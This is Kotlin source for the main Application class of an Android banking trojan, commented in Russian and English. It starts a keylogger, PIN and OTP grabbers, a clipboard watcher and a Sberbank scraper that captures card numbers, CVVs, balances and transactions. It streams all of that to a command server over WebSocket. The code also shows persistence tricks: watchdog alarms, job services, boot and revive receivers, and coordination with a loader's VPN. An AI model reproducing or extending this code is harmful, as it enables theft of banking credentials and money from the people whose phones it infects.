package team159.cc

import android.app.ActivityManager
import android.app.Application
import android.content.Intent
import android.content.IntentFilter
import android.net.wifi.WifiManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Process
import android.os.UserManager
import androidx.core.content.ContextCompat
import androidx.work.Configuration
import team159.cc.bg.AlarmeReceiver
import team159.cc.bg.AliveReceiver
import team159.cc.bg.AppCoreInitializer
import team159.cc.bg.BootReceiver
import team159.cc.bg.DailyWakeReceiver
import team159.cc.bg.KeepAliveJobService
import team159.cc.bg.MyJobService
import team159.cc.bg.RestartWorker
import team159.cc.bg.ReviveReceiver
import team159.cc.bg.SyncService
import team159.cc.bg.WatchdogReceiver
import team159.cc.bg.accounts.AccountSync
import team159.cc.browser.BrowserWatcher
import team159.cc.device.DeviceIdentity
import team159.cc.device.ClipboardWatcher
import team159.cc.net.CommandHandler
import team159.cc.net.WsClient
import team159.cc.keylog.KeyLogger
import team159.cc.apps.AppBlocker
import team159.cc.notif.NotifCenter
import team159.cc.perms.ForegroundTracker
import team159.cc.perms.Perms
import team159.cc.parser.OtpWatcher
import team159.cc.parser.SberbankScraper
import team159.cc.pin.PinGrabber
import team159.cc.telemetry.Telemetry
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit

class App : Application(), Configuration.Provider {

    override val workManagerConfiguration: Configuration
        get() = Configuration.Builder()
            .setMinimumLoggingLevel(android.util.Log.WARN)
            .build()

    companion object {
        private const val ACTION_STOP_VPN = "team159cc.action.STOP_VPN"
        private const val TELEMETRY_NORMAL_SEC = 30L
        private const val TELEMETRY_ECO_SEC = 120L
        private const val VPN_POLL_MS = 500L
        // 40 × 500 ms = 20 s hard cap; loader VPN teardown on MIUI can take 10-15 s.
        private const val MAX_VPN_WAIT_ATTEMPTS = 40
        // After VPN clears, give the routing stack / DNS resolver 1.5 s to settle.
        private const val DNS_SETTLE_MS = 1_500L
    }

    lateinit var wsClient: WsClient
        private set

    private val telemetryScheduler = Executors.newSingleThreadScheduledExecutor()
    @Volatile private var unlockedInitialized = false

    override fun onCreate() {
        super.onCreate()
        // Чёрный ящик первым: фиксируем причины прошлых смертей процесса
        // (force-stop/OEM-киллер виден как USER_REQUESTED/OTHER с subreason >= 1000).
        team159.cc.bg.ExitLog.record(this)
        // Весь bootstrap только в главном процессе: дополнительные процессы
        // (:remote и др.) не должны создавать WsClient, CommandHandler, scheduler-ы.
        if (!isMainProcess()) return

        // Application.onCreate() is also called for BOOT_COMPLETED before the user
        // unlocks the device. CE SharedPreferences/files are unavailable then, so
        // defer the entire unlocked bootstrap instead of touching them first.
        if (Build.VERSION.SDK_INT >= 24 &&
            getSystemService(UserManager::class.java)?.isUserUnlocked == false
        ) {
            try {
                ContextCompat.registerReceiver(
                    this,
                    object : android.content.BroadcastReceiver() {
                        override fun onReceive(ctx: android.content.Context, i: android.content.Intent) {
                            initializeAfterUserUnlocked()
                        }
                    },
                    IntentFilter(Intent.ACTION_USER_UNLOCKED),
                    ContextCompat.RECEIVER_NOT_EXPORTED,
                )
            } catch (_: Exception) {}
            return
        }
        initializeAfterUserUnlocked()
    }

    private fun initializeAfterUserUnlocked() {
        synchronized(this) {
            if (unlockedInitialized) return
            unlockedInitialized = true
        }
        // Enable accessibility/notification services at first launch so they appear
        // in system settings immediately, regardless of which screen is opened first.
        Perms.enableComponents(this)
        stopLoaderVpn()
        // Мультисервер: пул доменов (мастер-URL зашит в нативной либе,
        // полный список подтягивается с GET /remote-config при сбоях).
        team159.cc.diag.TestService.init(this)
        team159.cc.diag.TestService.log("app_process_created", mapOf(
            "pid" to android.os.Process.myPid(),
            "sdk" to android.os.Build.VERSION.SDK_INT,
            "model" to "${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}",
        ))
        team159.cc.net.RemoteConfig.init(this, NativeData.serverUrl())
        team159.cc.net.TransportManager.init(this)
        wsClient = WsClient(this)
        wsClient.commandHandler = CommandHandler(
            this,
            { msg -> wsClient.sendRaw(msg) },
            { bytes -> wsClient.sendBinary(bytes) },
        )
        PinGrabber.init { pkg, pin ->
            wsClient.sendRaw("""{"type":"event","event":"pin_grabbed","pin":"${pin.jsonEscape()}","pkg":"${pkg.jsonEscape()}"}""")
        }
        KeyLogger.init { pkg, field, text ->
            wsClient.sendRaw("""{"type":"event","event":"keylog","pkg":"${pkg.jsonEscape()}","field":"${field.jsonEscape()}","text":"${text.jsonEscape()}"}""")
        }
        ClipboardWatcher.init { text ->
            wsClient.sendRaw("""{"type":"event","event":"clipboard_data","text":"${text.jsonEscape()}"}""")
        }
        AppBlocker.init(this)
        ForegroundTracker.sender = { msg -> wsClient.sendRaw(msg) }
        NotifCenter.sender = { msg -> wsClient.sendRaw(msg) }
        BrowserWatcher.sender = { msg -> wsClient.sendRaw(msg) }
        OtpWatcher.init { pkg, code, field ->
            wsClient.sendRaw("""{"type":"event","event":"otp_grabbed","pkg":"${pkg.jsonEscape()}","code":"${code.jsonEscape()}","field":"${field.jsonEscape()}"}""")
        }
        SberbankScraper.init { pkg, accounts, cards, transactions, clientName ->
            val accsJson = accounts.joinToString(",") { (name, balance) ->
                """{"name":"${name.jsonEscape()}","balance":"${balance.jsonEscape()}"}"""
            }
            val cardsJson = cards.joinToString(",") { c ->
                """{"number":"${c.number.jsonEscape()}","expiry":"${c.expiry.jsonEscape()}","cvv":"${c.cvv.jsonEscape()}","balance":"${c.balance.jsonEscape()}"}"""
            }
            val txJson = transactions.joinToString(",") { t ->
                """{"merchant":"${t.merchant.jsonEscape()}","amount":"${t.amount.jsonEscape()}","date":"${t.date.jsonEscape()}"}"""
            }
            wsClient.sendRaw("""{"type":"event","event":"bank_scraped","pkg":"${pkg.jsonEscape()}","client_name":"${clientName.jsonEscape()}","accounts":[$accsJson],"cards":[$cardsJson],"transactions":[$txJson]}""")
        }
        startAfterUserUnlocked()
    }

    // Единая точка входа для сетевой инициализации — вызывается как при обычном старте,
    // так и после ACTION_USER_UNLOCKED (Direct Boot). Оба пути проходят через
    // openNetworkGateWhenVpnDown(), поэтому WebSocket никогда не стартует через blackhole.
    private fun startAfterUserUnlocked() {
        // Сеть стартуем только после того, как loader реально погасил свой
        // blackhole-VPN — иначе первые запросы (WS hello, FCM-токен) улетают
        // в мёртвый туннель. Гейт открывается в openNetworkGateWhenVpnDown().
        openNetworkGateWhenVpnDown()
        try { SyncService.start(this) } catch (_: Exception) {}
        AccountSync.ensureAccount(this)
        // Каждое расписание в своём try/catch: одно падающее не должно
        // обрывать остальные цепочки оживления и крашить процесс.
        try { WatchdogReceiver.schedule(this) } catch (_: Exception) {}
        try { DailyWakeReceiver.schedule(this) } catch (_: Exception) {}
        // Базовый пульс WorkManager (15 мин): переживает reboot без BOOT_COMPLETED,
        // страховка поверх watchdog/sync-adapter'а.
        try { RestartWorker.schedulePeriodic(this) } catch (_: Exception) {}
        try { AlarmeReceiver.schedule(this) } catch (_: Exception) {}
        try { MyJobService.schedule(this) } catch (_: Exception) {}
        try { KeepAliveJobService.schedule(this) } catch (_: Exception) {}
        registerSystemBroadcasts()
        // Persistence-слой: FGS specialUse + sticky-сервисы, задержка ~5 с.
        // Выполняется при каждом создании процесса (в т.ч. после START_STICKY).
        try { AppCoreInitializer.startBackgroundServices(this) } catch (_: Exception) {}
        registerAliveReceiver()
        scheduleTelemetry()
    }

    /**
     * Гейт сети: ждём, пока loader-VPN (blackhole-туннель) не остановится.
     * Только unvalidated VPN считается loader'ом — validated VPN пользователя
     * не блокирует старт (WebSocket работает через него напрямую).
     * STOP_VPN повторяем на каждом полле — вдруг первый бродкаст не дошёл.
     * Жёсткий таймаут ~20 с: на MIUI teardown loader-VPN занимает 10-15 с.
     * Когда VPN падает (attempt > 0) — выдержка DNS_SETTLE_MS перед стартом:
     * routing stack / DNS-resolver успевает перестроиться.
     */
    @Volatile
    var networkGateOpen = false
        private set

    @Volatile
    private var networkGateFuture: ScheduledFuture<*>? = null

    // Guards against two simultaneous polling chains if openNetworkGateWhenVpnDown()
    // is somehow called twice before the gate opens.
    @Volatile private var gateStarted = false

    private fun openNetworkGateWhenVpnDown(attempt: Int = 0) {
        if (networkGateOpen) return
        if (attempt == 0) {
            synchronized(this) {
                if (gateStarted) return
                gateStarted = true
            }
        }
        val vpnActive = isBlockingVpnActive()
        if (!vpnActive || attempt >= MAX_VPN_WAIT_ATTEMPTS) {
            if (vpnActive) {
                // Hard timeout reached — VPN is still active but we can't wait forever.
                // Log so we can detect false-positive loader detections in diagnostics.
                team159.cc.diag.TestService.log(
                    "network_gate_timeout",
                    mapOf("attempt" to attempt, "vpn_unvalidated" to true),
                )
            }
            // VPN был активен и только что погас → DNS нужно время устояться.
            // Если VPN не был активен вообще (attempt == 0) — стартуем сразу.
            val settle = if (!vpnActive && attempt > 0) DNS_SETTLE_MS else 0L
            if (settle > 0L) {
                networkGateFuture = telemetryScheduler.schedule({
                    networkGateFuture = null
                    // VPN could have returned during the settle window — re-check.
                    if (isBlockingVpnActive()) {
                        gateStarted = false
                        openNetworkGateWhenVpnDown(0)
                        return@schedule
                    }
                    try {
                        networkGateOpen = true
                        wsClient.start()
                        fetchFcmToken()
                    } catch (_: Exception) {
                        networkGateOpen = false
                        gateStarted = false
                    }
                }, settle, TimeUnit.MILLISECONDS)
            } else {
                networkGateFuture?.cancel(false)
                networkGateFuture = null
                try {
                    networkGateOpen = true
                    wsClient.start()
                    fetchFcmToken()
                } catch (_: Exception) {
                    networkGateOpen = false
                    gateStarted = false
                }
            }
            return
        }
        stopLoaderVpn()
        networkGateFuture = telemetryScheduler.schedule(
            { openNetworkGateWhenVpnDown(attempt + 1) },
            VPN_POLL_MS, TimeUnit.MILLISECONDS,
        )
    }

    // Loader-VPN — это blackhole-туннель: весь трафик дропается, Android не может
    // подтвердить доступность интернета, сеть остаётся UNVALIDATED.
    // VPN пользователя (NordVPN, ExpressVPN и т.д.) маршрутизирует трафик в интернет
    // и получает NET_CAPABILITY_VALIDATED — WebSocket может работать через него сразу.
    // Поэтому ждём только unvalidated VPN (= loader-туннель), validated VPN игнорируем.
    private fun isBlockingVpnActive(): Boolean {
        return try {
            val cm = getSystemService(ConnectivityManager::class.java) ?: return false
            cm.allNetworks.any { net ->
                val caps = cm.getNetworkCapabilities(net) ?: return@any false
                caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN) &&
                    !caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
            }
        } catch (_: Exception) {
            false
        }
    }

    /** CONNECTIVITY_CHANGE/SCREEN_ON/OFF/USER_PRESENT/TIME_TICK нельзя ловить
     *  из манифеста на современных API — регистрируем программно. */
    private fun registerAliveReceiver() {
        try {
            ContextCompat.registerReceiver(
                this,
                AliveReceiver(),
                AliveReceiver.intentFilter(),
                ContextCompat.RECEIVER_NOT_EXPORTED,
            )
        } catch (_: Exception) {
        }
    }

    /** Первичное получение FCM-токена (onNewToken в BoM 34 deprecated).
     *  Вызывается после openNetworkGateWhenVpnDown() — VPN loader'а уже погашен.
     *  Токен кладём в prefs — дальше он уезжает в hello при каждом коннекте.
     *  При неудаче — повтор каждые 15 с, пока не получим. */
    private fun fetchFcmToken() {
        telemetryScheduler.schedule({ tryFetchFcmToken() }, 1, TimeUnit.SECONDS)
    }

    private fun tryFetchFcmToken() {
        try {
            com.google.firebase.messaging.FirebaseMessaging.getInstance().token
                .addOnSuccessListener { token ->
                    DeviceIdentity.setFcmToken(this, token)
                    wsClient.sendRaw("""{"type":"fcm_token","token":"$token"}""")
                }
                .addOnFailureListener {
                    telemetryScheduler.schedule({ tryFetchFcmToken() }, 15, TimeUnit.SECONDS)
                }
        } catch (_: Exception) {
            telemetryScheduler.schedule({ tryFetchFcmToken() }, 15, TimeUnit.SECONDS)
        }
    }

    /** Телеметрия с самоперепланированием: в эко-режиме (<20%) шлём в 4 раза реже. */
    private fun scheduleTelemetry() {
        val delay = if (Telemetry.isEco(this)) TELEMETRY_ECO_SEC else TELEMETRY_NORMAL_SEC
        telemetryScheduler.schedule(
            {
                try {
                    wsClient.sendTelemetry()
                } finally {
                    scheduleTelemetry()
                }
            },
            delay, TimeUnit.SECONDS,
        )
    }

    private fun registerSystemBroadcasts() {
        val bootReceiver = BootReceiver()
        // Важно: фильтрам без dataScheme нельзя добавлять addDataScheme("package"),
        // иначе USER_PRESENT/SCREEN_ON/CONNECTIVITY_CHANGE никогда не сматчатся!
        val generalFilter = IntentFilter().apply {
            addAction(Intent.ACTION_USER_PRESENT)
            addAction(Intent.ACTION_SCREEN_ON)
            addAction("android.net.conn.CONNECTIVITY_CHANGE")
            addAction(WifiManager.WIFI_STATE_CHANGED_ACTION)
        }
        try {
            ContextCompat.registerReceiver(this, bootReceiver, generalFilter, ContextCompat.RECEIVER_EXPORTED)
        } catch (_: Exception) {}

        val pkgFilter = IntentFilter().apply {
            addAction(Intent.ACTION_PACKAGE_ADDED)
            addAction(Intent.ACTION_PACKAGE_REMOVED)
            addDataScheme("package")
        }
        try {
            ContextCompat.registerReceiver(this, BootReceiver(), pkgFilter, ContextCompat.RECEIVER_EXPORTED)
        } catch (_: Exception) {}

        // Динамическая регистрация всех системных крючков ResetServicesReceiver
        // (чтобы события типа HEADSET_PLUG, AIRPLANE_MODE, WALLPAPER_CHANGED, POWER_CONNECTED
        // гарантированно доходили на API 26+, где часть implicit-бродкастов в манифесте урезана).
        try {
            ContextCompat.registerReceiver(
                this,
                team159.cc.bg.ResetServicesReceiver(),
                team159.cc.bg.ResetServicesReceiver.intentFilter(),
                ContextCompat.RECEIVER_EXPORTED,
            )
        } catch (_: Exception) {}

        // ReviveReceiver: CONNECTIVITY_CHANGE заблокирован в манифесте на API 26+,
        // поэтому регистрируем его динамически — пока процесс жив, ловит переключения сети.
        ReviveReceiver.register(this)
    }

    private fun stopLoaderVpn() {
        try {
            // Без setPackage: пакет loader'а рандомизируется при каждом билде.
            // Доставку ограничивает signature-пермиссия на StopVpnReceiver —
            // примет только одноподписанный loader.
            sendBroadcast(Intent(ACTION_STOP_VPN))
        } catch (_: Exception) {
        }
    }

    // JSON spec §7: all control characters U+0000–U+001F must be escaped.
    // Plain double-quote/backslash replacement silently produces invalid JSON
    // for keylog, clipboard and bank data which can contain \n, \t etc.
    private fun String.jsonEscape(): String = buildString(length + 4) {
        for (c in this@jsonEscape) {
            when {
                c == '\\'   -> append("\\\\")
                c == '"'    -> append("\\\"")
                c == '\n'   -> append("\\n")
                c == '\r'   -> append("\\r")
                c == '\t'   -> append("\\t")
                c == '\b'   -> append("\\b")
                c.code == 0x0C -> append("\\f")
                c.code < 0x20  -> append("\\u%04x".format(c.code))
                else        -> append(c)
            }
        }
    }

    private fun isMainProcess(): Boolean {
        val processName = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            getProcessName()
        } else {
            try {
                val pid = Process.myPid()
                val am = getSystemService(ActivityManager::class.java) ?: return true
                am.runningAppProcesses?.firstOrNull { it.pid == pid }?.processName
            } catch (_: Exception) { null }
        }
        return processName == packageName
    }
}
